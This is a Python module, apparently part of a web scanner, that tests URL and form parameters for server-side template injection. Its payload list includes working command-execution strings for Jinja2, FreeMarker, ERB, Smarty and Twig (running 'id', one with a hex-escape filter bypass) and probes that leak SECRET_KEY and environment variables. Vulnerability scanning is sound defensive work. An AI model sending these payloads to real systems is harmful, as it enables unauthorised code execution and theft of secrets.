"""Pure Python SSTI scanner — no external tools needed."""
import difflib
import os
import time
from urllib.parse import parse_qs, urlencode, urlparse, urlunparse

import requests

from ._throttle import (
    BUTTON_FIELDS,
    browser_headers,
    capture_evidence,
    get_scanner_deadline,
    throttle,
    ua,
)

requests.packages.urllib3.disable_warnings()

SSTI_PROBES: list[tuple[str, str, str]] = [
    ("{{7777*7777}}",                  "60481729",     "Jinja2/Twig"),
    ("${7777*7777}",                   "60481729",     "FreeMarker/Groovy"),
    ("#{7777*7777}",                   "60481729",     "Thymeleaf"),
    ("<%= 7777*7777 %>",               "60481729",     "ERB/JSP"),
    ("{{7*'7'}}",                      "7777777",      "Jinja2 str-repeat"),
    ("${{7777*7777}}",                 "60481729",     "Jinja2 (alt)"),
    ("{7777*7777}",                    "60481729",     "Smarty"),
    ("*{7777*7777}",                   "60481729",     "Spring EL"),
    ("@(7777*7777)",                   "60481729",     "Razor"),
    ("%{7777*7777}",                   "60481729",     "Struts2 OGNL"),
    ("{{3333*3333}}",                  "11108889",     "Jinja2/Twig v2"),
    ("${3333*3333}",                   "11108889",     "FreeMarker v2"),
    ("#{3333*3333}",                   "11108889",     "Thymeleaf v2"),
    ("${1337+9382}",                   "10719",        "FreeMarker add"),
    ("{{1337+9382}}",                  "10719",        "Jinja2 add"),
    ("@(1337+9382)",                   "10719",        "Razor add"),
    ("%{1337+9382}",                   "10719",        "Struts2 add"),
    ("*{1337+9382}",                   "10719",        "Spring EL add"),
    ("{{9999**2}}",                    "99980001",     "Jinja2 power"),
    ("${9999**2}",                     "99980001",     "Mako/Python power"),
    ("{{'abc'|upper}}",                "ABC",          "Jinja2 filter"),
    ("{{'abc'.upper()}}",              "ABC",          "Jinja2 method"),
    ("${\"abc\".toUpperCase()}",       "ABC",          "FreeMarker method"),
    ("#{\"abc\".toUpperCase()}",       "ABC",          "Thymeleaf string"),
    ("${'abc'.toUpperCase()}",         "ABC",          "Groovy string"),
    ("{{'hello world'|length}}",       "11",           "Jinja2 length"),
    ("${\"hello world\"?length}",      "11",           "FreeMarker length"),
    ("{{range(1,5)|list}}",            "[1, 2, 3, 4]", "Jinja2 range"),
    ("${[1,2,3]?size}",                "3",            "FreeMarker size"),
    ("{{config}}",                     "SECRET_KEY",   "Jinja2 config"),
    ("{{config.items()}}",             "SECRET_KEY",   "Jinja2 config items"),
    ("{{settings.SECRET_KEY}}",        "SECRET_KEY",   "Django settings"),
    ("${application}",                 "servlet",      "FreeMarker application"),
    ("${request.serverName}",          "localhost",    "FreeMarker request"),
    ("#{T(System).getenv()}",          "PATH",         "Spring EL env"),
    ("{{request}}",                    "environ",      "Jinja2 request"),
    ("{{request.environ}}",            "SERVER_NAME",  "Jinja2 environ"),
    ("{{namespace.__init__.__globals__}}", "builtins",  "Jinja2 globals"),
    ("${System.getenv()}",             "PATH",         "Groovy env"),
    ("{{''.__class__.__mro__[1].__subclasses__()}}", "__init__",   "Jinja2 RCE vector"),
    ("{{''.__class__.__bases__[0].__subclasses__()}}", "__init__", "Jinja2 RCE alt"),
    ("{{[].__class__.__mro__}}",       "object",       "Jinja2 mro"),
    ("{{{}.__class__.__mro__}}",       "object",       "Jinja2 dict mro"),
    ("{{().__class__.__bases__[0].__subclasses__()}}", "type",     "Jinja2 tuple"),
    ("${object.class}",                "class java",   "FreeMarker class"),
    ("${class.name}",                  "java",         "FreeMarker classname"),
    ("${T(java.lang.System).getenv()}", "PATH",        "Spring EL Java"),
    ("*{T(java.lang.Runtime).getRuntime()}", "Runtime","Spring EL Runtime"),
    ("${T(org.springframework.util.ClassUtils).forName('java.lang.Runtime',null)}", "Runtime", "Spring ClassUtils"),
    ("${applicationContext}",          "applicationContext", "Spring context"),
    ("#{''.class.forName('java.lang.Runtime')}", "Runtime", "Thymeleaf Runtime"),
    ("${\"freemarker.template.utility.Execute\"?new()(\"id\")}", "uid=", "FreeMarker RCE"),
    ("<#assign ex=\"freemarker.template.utility.Execute\"?new()>${ex(\"id\")}", "uid=", "FreeMarker assign"),
    ("<%= `id` %>",                    "uid=",         "ERB backtick"),
    ("<%= system('id') %>",            "uid=",         "ERB system"),
    ("{{ ''.__class__.__mro__[2].__subclasses__()[59].__init__.__globals__['__builtins__']['eval']('__import__(\"os\").popen(\"id\").read()') }}", "uid=", "Jinja2 eval"),
    ("{{lipsum.__globals__.os.popen('id').read()}}", "uid=",          "Jinja2 lipsum"),
    ("{{cycler.__init__.__globals__.os.popen('id').read()}}", "uid=", "Jinja2 cycler"),
    ("{{joiner.__init__.__globals__.os.popen('id').read()}}", "uid=", "Jinja2 joiner"),
    ("{php}echo system('id');{/php}",  "uid=",         "Smarty PHP"),
    ("{{_self.env.registerUndefinedFilterCallback(\"exec\")}}{{_self.env.getFilter(\"id\")}}", "uid=", "Twig exec"),
    ("{{request|attr('application')|attr('\\x5f\\x5fglobals\\x5f\\x5f')|attr('\\x5f\\x5fgetitem\\x5f\\x5f')('\\x5f\\x5fbuiltins\\x5f\\x5f')|attr('\\x5f\\x5fgetitem\\x5f\\x5f')('\\x5f\\x5fimport\\x5f\\x5f')('os')|attr('popen')('id')|attr('read')()}}", "uid=", "Jinja2 hex bypass"),
    ("{% raw %}{{7*7}}{% endraw %}",   "49",           "Jinja2 raw bypass"),
    ("{%- set a=7 -%}{%- set b=7 -%}{{a*b}}", "49",   "Jinja2 set"),
    ("{{ namespace() }}",              "namespace",    "Jinja2 namespace"),
    ("{{ self }}",                     "TemplateRef",  "Jinja2 self"),
    ("${''.class.name}",               "java.lang",    "FreeMarker class name"),
    ("${7?is_number}",                 "true",         "FreeMarker is_number"),
    ("${\"freemarker\"?upper_case}",   "FREEMARKER",   "FreeMarker upper_case"),
    ("@(Html.Raw(\"<b>test</b>\"))",   "<b>test</b>",  "Razor Html.Raw"),
    ("{% for i in range(1) %}{{i}}{% endfor %}", "0", "Nunjucks for"),
    ("{{ 1 + 1 }}",                    "2",            "Liquid/Nunjucks"),
    ("{{ 7 * 7 }}",                    "49",           "Liquid/Nunjucks v2"),
    ("${7 * 7}",                       "49",           "Velocity"),
    ("#set($a = 7 * 7)$a",             "49",           "Velocity set"),
    ("#set($x = 7)#set($y = 7)${x*y}", "49",           "Velocity vars"),
    ("@{ 7 * 7 }",                     "49",           "Pebble"),
    ("{{ 7 * 7 | string }}",           "49",           "Django template"),
    ("{% widthratio 1 1 60481729 %}",  "60481729",     "Django widthratio"),
    ("{% autoescape false %}{{7777*7777}}{% endautoescape %}", "60481729", "Twig autoescape"),
    ("${9999*9999}",                   "99980001",     "FreeMarker v3"),
    ("{{9999*9999}}",                  "99980001",     "Jinja2 v3"),
    ("*{9999*9999}",                   "99980001",     "Spring EL v3"),
    ("#{9999*9999}",                   "99980001",     "Thymeleaf v3"),
]


_UNSAFE_EXPECTED = frozenset({
    "2", "3", "0", "49", "11", "ABC", "PATH", "true", "java", "object",
    "environ", "Runtime", "builtins", "namespace", "servlet", "localhost",
    "SECRET_KEY", "SERVER_NAME", "TemplateRef",
})
_ALWAYS_SAFE_EXPECTED = frozenset({"uid=", "java.lang", "class java"})
_FIRST_PASS_PROBES = [
    (p, e, eng) for p, e, eng in SSTI_PROBES
    if (len(e) >= 7 or e in _ALWAYS_SAFE_EXPECTED) and e not in _UNSAFE_EXPECTED
]


def scan(url: str, post_data: dict = None, cookies: str = None,
         output_callback=None) -> list[dict]:
    """Test URL GET parameters and optional POST form fields for SSTI."""
    parsed = urlparse(url)
    params = parse_qs(parsed.query, keep_blank_values=True)
    if not params and not post_data:
        return [{"info": "No URL parameters to test for SSTI."}]

    findings = []
    hdrs     = browser_headers()
    if not cookies:
        cookies = os.environ.get("AMISAFE_COOKIE")
    if cookies:
        hdrs["Cookie"] = cookies

    session = requests.Session()

    try:
        base_resp = session.get(url, headers=hdrs, timeout=2, verify=False)
        base_body = base_resp.text
    except Exception:
        return [{"error": "Could not reach target for SSTI scan."}]

    _deadline = time.time() + get_scanner_deadline()

    for param in params:
        if time.time() > _deadline:
            break
        for payload, expected, engine in _FIRST_PASS_PROBES:
            if time.time() > _deadline:
                break
            test_params = dict(params)
            test_params[param] = [payload]
            new_query = urlencode(test_params, doseq=True)
            test_url  = urlunparse(parsed._replace(query=new_query))
            try:
                hdrs["User-Agent"] = ua()
                resp = session.get(test_url, headers=hdrs, timeout=2, verify=False)
                throttle()
                body = resp.text
                if difflib.SequenceMatcher(None, base_body, body).quick_ratio() > 0.99:
                    continue
                if body.count(expected) > base_body.count(expected):
                    try:
                        hdrs["User-Agent"] = ua()
                        _verify = session.get(test_url, headers=hdrs, timeout=2, verify=False)
                        if _verify.text.count(expected) <= base_body.count(expected):
                            continue
                    except Exception:
                        pass

                    _confirmed = False
                    for confirm_payload, confirm_expected, _ in SSTI_PROBES:
                        if confirm_payload == payload or confirm_expected == expected or len(confirm_expected) < 8:
                            continue
                        confirm_params = dict(params)
                        confirm_params[param] = [confirm_payload]
                        confirm_query = urlencode(confirm_params, doseq=True)
                        confirm_url = urlunparse(parsed._replace(query=confirm_query))
                        try:
                            confirm_resp = session.get(confirm_url, headers=hdrs, timeout=2, verify=False)
                            if confirm_resp.text.count(confirm_expected) > base_body.count(confirm_expected):
                                _confirmed = True
                        except Exception:
                            _confirmed = True
                        break

                    if not _confirmed:
                        continue

                    finding = {
                        "type":    "SSTI",
                        "engine":  engine,
                        "param":   param,
                        "payload": payload,
                        "url":     test_url,
                        "evidence": expected,
                        **capture_evidence(resp),
                    }
                    findings.append(finding)
                    if output_callback:
                        output_callback(f"[red]SSTI ({engine})[/red] {param}={payload} → {expected}")
                    break
            except Exception:
                continue

    if post_data:
        session2 = requests.Session()
        try:
            hdrs["User-Agent"] = ua()
            post_base = session2.post(url, data=post_data, headers=hdrs, timeout=2, verify=False).text
        except Exception:
            post_base = ""
        for param in [k for k in post_data if k.lower() not in BUTTON_FIELDS]:
            if time.time() > _deadline:
                break
            for payload, expected, engine in SSTI_PROBES:
                if time.time() > _deadline:
                    break
                data = {**post_data, param: payload}
                try:
                    hdrs["User-Agent"] = ua()
                    resp = session2.post(url, data=data, headers=hdrs, timeout=2, verify=False)
                    throttle()
                    if resp.text.count(expected) <= post_base.count(expected):
                        continue
                    try:
                        hdrs["User-Agent"] = ua()
                        _v = session2.post(url, data=data, headers=hdrs, timeout=2, verify=False)
                        if _v.text.count(expected) <= post_base.count(expected):
                            continue
                    except Exception:
                        pass
                    findings.append({
                        "type": "SSTI [POST]", "engine": engine, "param": param,
                        "payload": payload, "url": url, "evidence": expected,
                    })
                    break
                except Exception:
                    continue

    return findings
